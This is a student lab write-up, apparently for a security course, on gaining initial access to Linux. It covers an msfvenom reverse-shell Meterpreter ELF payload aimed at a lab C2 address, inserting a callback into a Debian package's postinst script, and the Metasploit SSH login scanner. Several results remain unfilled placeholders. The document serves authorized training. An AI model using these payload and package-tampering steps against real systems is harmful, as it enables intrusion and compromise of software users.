# Week 10 - Initial Access on Linux

## Lab Overview

In this lab, I explored three different methods of gaining initial access to a Linux system. These techniques included creating a malicious ELF executable, modifying a Debian package to execute a payload during installation, and using known credentials to establish an SSH session.

The goal was to understand how attackers can gain an initial foothold on Linux systems and how different methods of payload delivery compare to the Windows techniques covered in previous labs.

## Lab Environment

| Component | Description |
|-----------|-------------|
| Attacker | Kali Linux |
| Target | Assigned Linux container |
| Target OS | Ubuntu Linux |
| C2 Platform | Metasploit Framework |
| Network | EasyTier private network |
| C2 IP | 192.168.77.60 (lab example) |
| Tools | Metasploit, msfvenom, SSH, dpkg, EasyTier |

---

## Task 1 - Setting Up the Lab Environment

### Step 1: Connecting to the Linux Container

**What I did:**

The first part of the lab involved accessing my assigned Linux container and configuring EasyTier to establish communication between the container, the lab server, and my Kali machine.

I started by installing EasyTier and configuring its systemd service.

```bash
curl -fsSL "https://github.com/EasyTier/EasyTier/blob/main/script/install.sh?raw=true" | sudo bash -s install
```

After installing EasyTier, I stopped and disabled the existing service configuration.

```bash
sudo systemctl stop easytier@.service
sudo systemctl disable easytier@.service
```

I then replaced the existing service configuration with the provided lab configuration and reloaded systemd.

```bash
sudo systemctl daemon-reload
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
```

To verify that EasyTier was running, I used:

```bash
sudo systemctl status easytier.service
sudo easytier-cli peer
```

**What this accomplishes:**

EasyTier creates a private network that allows the Kali machine and Linux container to communicate. This connection is necessary for transferring files and receiving connections during the later exercises.

**Screenshot 1 - EasyTier Configuration**

[INSERT SCREENSHOT 1 HERE - Show the EasyTier service running and the peer list displaying the connected lab machines.]

### Step 2: Verifying SSH on Kali

**What I did:**

I checked whether the SSH service was running on my Kali machine.

```bash
ps -ef | grep sshd
```

If SSH was not available, the lab instructions provided the following commands to install and enable it:

```bash
sudo apt update
sudo apt install openssh-server
sudo systemctl enable ssh
sudo systemctl start ssh
```

**What this accomplishes:**

SSH allows remote terminal access between Linux systems and provides a way to manage machines over the network.

**Screenshot 2 - SSH Verification**

[INSERT SCREENSHOT 2 HERE - Show the SSH service running on Kali.]

---

## Task 2 - Creating a Linux ELF Backdoor

### Step 1: Generating the Payload

**What I did:**

I used `msfvenom` to create a Linux-compatible Meterpreter payload.

In previous Windows labs, executable payloads were generated using the PE executable format. Linux uses ELF (Executable and Linkable Format), so the output format needed to be changed.

The payload selected for this lab was:

```text
linux/x64/meterpreter/reverse_tcp
```

The lab's example command was:

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=C2_PORT -f elf -o backdoor
```

The important options were:

| Option | Purpose |
|--------|---------|
| `-p` | Selects the payload |
| `LHOST` | Specifies the callback IP address |
| `LPORT` | Specifies the callback port |
| `-f elf` | Generates a Linux executable |
| `-o backdoor` | Names the output file |

**What this accomplishes:**

The generated executable is designed to establish a reverse Meterpreter connection to the attacker-controlled listener when executed on the Linux target.

**Screenshot 3 - ELF Payload Generation**

[INSERT SCREENSHOT 3 HERE - Show msfvenom generating the ELF executable.]

### Step 2: Transferring and Executing the Payload

**What I did:**

The next step was to stage the generated executable on Kali and transfer it to the assigned Linux container.

I used the same general file-transfer approach from earlier Windows labs, with Python's HTTP server serving files over the network.

```bash
python3 -m http.server 8000
```

After transferring the ELF executable to the Linux container, the lab called for executing it and receiving the connection through a Metasploit handler.

**What this accomplishes:**

This demonstrates how a malicious Linux executable can be delivered to a system and used to establish an interactive session with a remote C2 platform.

### Step 3: Verifying the Meterpreter Session

**What I did:**

Once the payload was executed, the objective was to confirm that Meterpreter had established a connection to the Linux target.

The assignment specifically required running the `hostname` command through the Metasploit session.

**Screenshot 4 - Successful Meterpreter Connection**

[INSERT SCREENSHOT 4 HERE - REQUIRED: Show the Metasploit session and the hostname command being executed against the Linux target.]

**What this demonstrates:**

A successful connection establishes an initial foothold on the Linux system. From this session, additional information about the target can be collected.

---

## Task 3 - Linux Meterpreter Enumeration

### Step 1: Comparing Windows and Linux Commands

**What I did:**

After establishing a Meterpreter session, the next objective was to compare Linux enumeration capabilities with the commands used during the previous Windows exercises.

The assignment required testing six Meterpreter enumeration commands and recording whether they worked on Linux.

### Enumeration Results

| Command | Worked on Linux? | Notes |
|---------|------------------|-------|
| `sysinfo` | [Y/N] | [Record output] |
| `getuid` | [Y/N] | [Record output] |
| `getpid` | [Y/N] | [Record output] |
| `ps` | [Y/N] | [Record output] |
| `ipconfig` | [Y/N] | [Record output] |
| `shell` | [Y/N] | [Record output] |

*These are suggested commands for the comparison. Replace them with the six commands actually tested and record their real results.*

**What this demonstrates:**

Although Meterpreter is available for both Windows and Linux, its capabilities can vary depending on the operating system and payload type.

Testing each command helps identify which enumeration techniques are transferable between platforms and which require different tools.

**Screenshot 5 - Linux Meterpreter Enumeration**

[INSERT SCREENSHOT 5 HERE - Show enumeration commands being executed and their output in the Meterpreter session.]

---

## Task 4 - Modifying a Debian Package

### Step 1: Obtaining a Legitimate Package

**What I did:**

The next exercise involved modifying a legitimate Debian installation package to demonstrate how software installation can become an initial-access method.

The assignment used Wave Terminal as its example application.

```text
waveterm-linux-amd64-0.14.5.deb
```

Debian packages contain application files, metadata, and optional installation scripts.

These scripts can execute automatically during installation.

### Step 2: Extracting the Package

**What I did:**

I used `dpkg-deb` to extract the package contents into a directory that could be inspected and modified.

```bash
dpkg-deb -R waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5
cd waveterm-linux-amd64-0.14.5/
cd DEBIAN/
ls
```

**What this accomplishes:**

The `-R` option extracts both the application files and the Debian package control files.

The `DEBIAN` directory contains package metadata and maintainer scripts that can execute during installation.

**Screenshot 6 - Extracted Debian Package**

[INSERT SCREENSHOT 6 HERE - Show the extracted package directory and the contents of the DEBIAN folder.]

### Step 3: Examining the Post-Installation Script

**What I did:**

I examined the package's `postinst` script using a text editor.

```bash
nano postinst
```

The `postinst` file is a maintainer script that Debian's package manager executes after unpacking the application's files.

During this exercise, the installation script was modified to include a callback payload that would run when the package was installed.

The lab also examined output redirection and background execution so the added process would not interrupt package installation.

**What this demonstrates:**

Debian installation scripts can execute with elevated privileges during software installation.

If an attacker modifies a trusted package before it reaches the user, the installation process may also execute unauthorized commands.

**Screenshot 7 - Modified Post-Installation Script**

[INSERT SCREENSHOT 7 HERE - Show the edited DEBIAN/postinst file with the added lab payload.]

### Step 4: Backing Up and Rebuilding the Package

**What I did:**

Before rebuilding the modified package, I preserved a copy of the original installation file.

```bash
cd ../../
mv waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5.deb.bk
```

I then used `dpkg-deb` to rebuild the modified directory into a Debian installation package.

```bash
dpkg-deb -b waveterm-linux-amd64-0.14.5
```

**What this accomplishes:**

The command packages the extracted directory into a new `.deb` file while retaining the modifications made to its installation scripts.

Keeping the original package provides a clean version for comparison and restoration after testing.

**Screenshot 8 - Rebuilt Debian Package**

[INSERT SCREENSHOT 8 HERE - Show the dpkg-deb rebuild process and the resulting package file.]

### Step 5: Testing the Modified Package

**What I did:**

The final part of this exercise involved testing the modified package on the assigned Linux container.

The package was installed using Debian's package manager while a Metasploit listener was configured to receive the expected callback.

The installation command was:

```bash
sudo dpkg -i waveterm-linux-amd64-0.14.5.deb
```

The objective was to verify that the installation completed and the additional payload initiated a connection back to the C2 system.

**What this demonstrates:**

Software packages can become a delivery mechanism for malicious code when an attacker can modify their contents.

This technique is particularly dangerous because package installation may execute maintainer scripts with root privileges.

**Screenshot 9 - Debian Package Installation**

[INSERT SCREENSHOT 9 HERE - Show installation of the modified Debian package.]

**Screenshot 10 - Metasploit Callback**

[INSERT SCREENSHOT 10 HERE - Show the resulting connection on the C2 system, if successful.]

**Required Video Evidence:**

[INSERT VIDEO LINK HERE - The assignment requires a recording showing the .deb package being installed and the RAT connecting to the C2.]

### Step 6: Removing the Test Payload

**What I did:**

After testing, the assignment required deleting the temporary executable stored in the memory-backed `/dev/shm` directory.

```bash
sudo rm /dev/shm/runrun
```

This cleanup step removes the temporary test file from the target system.

---

## Task 5 - Initial Access Through SSH Credentials

### Step 1: Understanding Credential Reuse

**What I did:**

The final initial-access technique involved using valid SSH credentials to establish a remote session.

Unlike the previous methods, this exercise did not require executing a malicious application or modifying an installation package.

Instead, it demonstrated how access can be obtained when valid credentials are already known.

### Step 2: Configuring Metasploit SSH Login

**What I did:**

I used the Metasploit Framework's SSH login scanner to test authentication against my assigned Linux container.

The module used for the exercise was:

```text
auxiliary/scanner/ssh/ssh_login
```

I loaded the module and checked its available settings.

```bash
msfconsole
use auxiliary/scanner/ssh/ssh_login
show options
```

The important settings were:

| Setting | Purpose |
|---------|---------|
| `RHOSTS` | Address of the target Linux container |
| `RPORT` | SSH service port |
| `USERNAME` | Account used for authentication |
| `PASSWORD` | Known lab account password |

I configured the module with the assigned container information and ran the authentication test.

**What this accomplishes:**

The SSH login module automates the process of attempting authentication against an SSH service.

In this lab, it was used with authorized course credentials rather than passwords obtained through an actual attack.

**Screenshot 11 - SSH Login Module Configuration**

[INSERT SCREENSHOT 11 HERE - Show the Metasploit ssh_login module and configured options. Hide any displayed password.]

### Step 3: Verifying the SSH Session

**What I did:**

After running the SSH login module, the objective was to confirm that a session had been established.

I used the following Metasploit command to display available sessions.

```bash
sessions
```

**What this demonstrates:**

Valid credentials can provide an attacker with initial access without requiring exploitation of a software vulnerability.

This exercise highlights how credential compromise and password reuse can become significant security risks.

**Screenshot 12 - Successful SSH Session**

[INSERT SCREENSHOT 12 HERE - REQUIRED: Show the output of the sessions command in Metasploit.]

---

## Task 6 - Verification and Cleanup

### Step 1: Verifying Initial Access

The lab covered three methods of gaining access to a Linux system.

| Technique | Objective | Verification |
|-----------|-----------|--------------|
| ELF Backdoor | Establish a reverse Meterpreter connection | Run `hostname` through the session |
| Modified Debian Package | Execute a payload during package installation | Confirm callback to Metasploit |
| SSH Credentials | Authenticate remotely with valid credentials | Display the active session using `sessions` |

Each method demonstrates a different initial-access opportunity.

### Step 2: Cleaning Up the Lab

**What I did:**

The final portion of the assignment focused on removing temporary files and terminating any sessions created during testing.

The cleanup process included:

- Removing temporary payload files.
- Closing active Meterpreter and SSH sessions.
- Stopping Metasploit listeners.
- Removing the modified package or restoring the original package.
- Checking for remaining test processes.

The purpose of cleanup was to return the assigned Linux environment to its original state and avoid leaving behind unnecessary processes or files.

**Screenshot 13 - Final Verification and Cleanup**

[INSERT SCREENSHOT 13 HERE - Show cleanup commands and verification that the temporary files or processes have been removed.]

---

## Conclusion

This lab demonstrated three different methods of obtaining initial access to a Linux system.

The first method involved creating an ELF executable with msfvenom and using Meterpreter to establish a remote connection. This showed how techniques previously used against Windows systems can be adapted to Linux.

The second method focused on modifying a Debian package. By examining the `postinst` script, I learned how software installation can execute additional commands with elevated privileges and how package tampering creates a security risk.

The third method involved authenticating to SSH using known credentials through Metasploit. This demonstrated that initial access does not always require a software exploit, since valid credentials can provide a direct path into a system.

Overall, this lab helped me better understand how initial access works on Linux, how different delivery methods can be used, and how Meterpreter and Metasploit can interact with a compromised system.

It also reinforced the importance of understanding software installation behavior, credential security, and the differences between Windows and Linux post-exploitation tools.